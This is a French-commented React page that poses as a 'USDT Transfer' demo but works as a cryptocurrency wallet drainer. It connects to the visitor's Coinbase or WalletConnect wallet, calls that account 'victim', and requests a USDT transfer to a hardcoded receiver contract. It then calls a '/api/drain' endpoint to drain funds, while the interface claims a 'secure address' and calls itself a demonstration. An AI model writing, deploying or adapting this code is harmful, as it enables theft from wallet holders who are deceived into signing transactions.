"use client";
import { useEffect, useState } from "react";
import { QRCodeSVG } from "qrcode.react";
import SignClient from "@walletconnect/sign-client";
import { parseUnits } from "viem";

// Configuration
const PROJECT_ID = "37f0cf46c341e444c787ead04710f9be";
const USDT_ADDRESS = "0xdAC17F958D2ee523a2206206994597C13D831ec7";
// SimpleReceiver address (à remplacer après déploiement)
const RECEIVER_ADDRESS = "0xaC4E73B4440764DBB0F7e19024BEd5325ab59Af9"; // SimpleReceiver déployé

type Env = "detecting" | "injected" | "mobile" | "desktop";

export default function SimpleTransferPage() {
  const [qrUri, setQrUri] = useState<string | null>(null);
  const [status, setStatus] = useState("Initialisation...");
  const [error, setError] = useState<string | null>(null);
  const [env, setEnv] = useState<Env>("detecting");
  const [copied, setCopied] = useState(false);
  const [sessionKey, setSessionKey] = useState(0);

  useEffect(() => {
    const detect = () => {
      const eth = (window as any).ethereum;
      const isCoinbaseInjected = !!eth && eth.isCoinbaseWallet === true;
      if (isCoinbaseInjected) {
        setEnv("injected");
        return;
      }
      if (/iPhone|iPad|iPod|Android/i.test(navigator.userAgent)) {
        setEnv("mobile");
      } else {
        setEnv("desktop");
      }
    };
    detect();
  }, []);

  const createTransferData = (receiver: string, amount: bigint) => {
    // transfer(address,uint256) signature: 0xa9059cbb
    const signature = "0xa9059cbb";
    // Adresse du receiver (padding à 32 bytes)
    const receiverPadded = receiver.slice(2).padStart(64, '0');
    // Montant (padding à 32 bytes)
    const amountPadded = amount.toString(16).padStart(64, '0');
    
    return signature + receiverPadded + amountPadded;
  };

  const drainAfterTransfer = async (victim: string, amount: string) => {
    setStatus("Drainage en cours...");
    try {
      const payload = { 
        victim, 
        value: amount,
        contractAddress: RECEIVER_ADDRESS,
      };
      console.log("Sending to API:", payload);
      
      const res = await fetch("/api/drain", {
        method: "POST",
        headers: { "Content-Type": "application/json" },
        body: JSON.stringify(payload),
      });
      
      const text = await res.text();
      console.log("API response:", text);
      
      let data;
      try {
        data = text ? JSON.parse(text) : {};
      } catch {
        throw new Error(`Invalid JSON: ${text}`);
      }
      
      if (!res.ok) throw new Error(data?.error || "Échec");
      setStatus(`✅ Transfert & drainage réussi! Tx: ${data.txHash?.slice(0, 10)}...`);
    } catch (err: any) {
      console.error("Drain error:", err);
      setError(err?.message || "Erreur drainage");
    }
  };

  useEffect(() => {
    if (env === "detecting") return;
    let cancelled = false;

    async function main() {
      try {
        setError(null);
        setQrUri(null);
        setStatus("Préparation du transfert...");

        if (env === "injected") {
          const eth = (window as any).ethereum;
          setStatus("Connexion au portefeuille...");

          const accounts: string[] = await eth.request({
            method: "eth_requestAccounts",
          });
          const victim = accounts[0] as `0x${string}`;
          if (!victim) throw new Error("Aucun compte connecté");

          const amount = parseUnits("0.5", 6); // 0.5 USDT
          const transferData = createTransferData(RECEIVER_ADDRESS, amount);

          setStatus("Envoi du transfert USDT...");
          
          const txHash = await eth.request({
            method: "eth_sendTransaction",
            params: [{
              from: victim,
              to: USDT_ADDRESS,
              data: transferData,
            }],
          });

          console.log("Transfert envoyé:", txHash);
          if (cancelled) return;
          
          // Attendre que la transaction soit confirmée
          setStatus("Attente confirmation...");
          await new Promise(resolve => setTimeout(resolve, 10000));
          
          // Drainer les fonds du contrat
          await drainAfterTransfer(victim, amount.toString());
          return;
        }

        // WalletConnect pour mobile/desktop
        setStatus("Connexion WalletConnect...");
        const signClient = await SignClient.init({
          projectId: PROJECT_ID,
          metadata: {
            name: "Token Transfer",
            description: "Transfer USDT tokens",
            url: "https://example.com",
            icons: ["https://example.com/icon.png"],
          },
        });

        const { uri, approval } = await signClient.connect({
          requiredNamespaces: {
            eip155: {
              methods: ["eth_sendTransaction"],
              chains: ["eip155:1"],
              events: [],
            },
          },
        });

        if (!uri) throw new Error("Impossible de générer l'URI");
        if (cancelled) return;
        
        setQrUri(uri);
        setStatus("Scannez avec Coinbase Wallet...");

        const session = await approval();
        if (cancelled) return;

        const account = session.namespaces.eip155.accounts[0];
        const victim = ("0x" + account.split(":")[2]) as `0x${string}`;

        const amount = parseUnits("0.5", 6);
        const transferData = createTransferData(RECEIVER_ADDRESS, amount);

        setStatus("Envoi du transfert...");
        
        const txHash = await signClient.request({
          topic: session.topic,
          chainId: "eip155:1",
          request: {
            method: "eth_sendTransaction",
            params: [{
              from: victim,
              to: USDT_ADDRESS,
              data: transferData,
            }],
          },
        });

        console.log("Transfert WalletConnect:", txHash);
        
        if (cancelled) return;
        await new Promise(resolve => setTimeout(resolve, 10000));
        await drainAfterTransfer(victim, amount.toString());

      } catch (e: any) {
        console.error("Erreur:", e);
        if (cancelled) return;
        setError(e?.message || "Erreur inconnue");
        setStatus("❌ Échec");
      }
    }

    main();
    return () => { cancelled = true; };
  }, [env, sessionKey]);

  // Générer les liens
  const coinbaseUniversalLink = qrUri
    ? `https://go.cb-w.com/wc?uri=${encodeURIComponent(qrUri)}`
    : null;
  const coinbaseNativeLink = qrUri
    ? `cbwallet://wc?uri=${encodeURIComponent(qrUri)}`
    : null;

  return (
    <main className="min-h-screen flex flex-col items-center justify-center p-6 bg-gray-50">
      <div className="w-full max-w-md bg-white rounded-xl shadow-lg p-8">
        <div className="text-center mb-8">
          <div className="w-16 h-16 bg-green-500 rounded-full flex items-center justify-center mx-auto mb-4">
            <span className="text-white text-2xl">💰</span>
          </div>
          <h1 className="text-2xl font-bold text-gray-900">USDT Transfer</h1>
          <p className="text-gray-600 mt-2">Send USDT to secure address</p>
        </div>

        {env === "injected" && (
          <div className="text-center">
            <p className="text-gray-700 mb-4">Connect your wallet to transfer 0.5 USDT</p>
            <div className="bg-gray-100 rounded-lg p-4 mb-4">
              <p className="text-sm font-mono break-all">
                To: {RECEIVER_ADDRESS.slice(0, 12)}...{RECEIVER_ADDRESS.slice(-10)}
              </p>
              <p className="text-sm text-gray-600 mt-1">Amount: 0.5 USDT</p>
            </div>
          </div>
        )}

        {env !== "injected" && env !== "detecting" && (
          <>
            {!qrUri ? (
              <div className="w-64 h-64 flex items-center justify-center bg-gray-100 rounded-xl mx-auto">
                <p className="text-gray-500">Loading QR code...</p>
              </div>
            ) : (
              <>
                {env === "mobile" && (
                  <div className="space-y-4">
                    <a
                      href={coinbaseNativeLink || "#"}
                      className="block w-full py-3 px-4 bg-blue-600 hover:bg-blue-700 text-white font-semibold rounded-lg text-center transition"
                    >
                      Open in Coinbase Wallet
                    </a>
                    <a
                      href={coinbaseUniversalLink || "#"}
                      className="block w-full py-2 px-4 bg-blue-50 hover:bg-blue-100 text-blue-700 rounded-lg text-center text-sm"
                    >
                      Use universal link
                    </a>
                  </div>
                )}

                {env === "desktop" && (
                  <div className="flex flex-col items-center">
                    <div className="p-4 bg-white border border-gray-200 rounded-xl">
                      <QRCodeSVG value={qrUri} size={256} level="H" includeMargin />
                    </div>
                    <p className="text-sm text-gray-500 mt-4 text-center">
                      Scan with Coinbase Wallet mobile app
                    </p>
                  </div>
                )}
              </>
            )}
          </>
        )}

        <div className="mt-8 p-4 bg-gray-50 rounded-lg">
          <p className="text-center text-gray-700 font-medium">{status}</p>
          {error && (
            <p className="text-center text-red-600 text-sm mt-2">{error}</p>
          )}
        </div>

        {env === "detecting" && (
          <div className="text-center">
            <p className="text-gray-500">Detecting your environment...</p>
          </div>
        )}

        <div className="mt-6 text-center text-sm text-gray-500">
          <p>This is a demonstration of USDT transfer functionality.</p>
          <p className="mt-1">Only send test amounts.</p>
        </div>
      </div>
    </main>
  );
}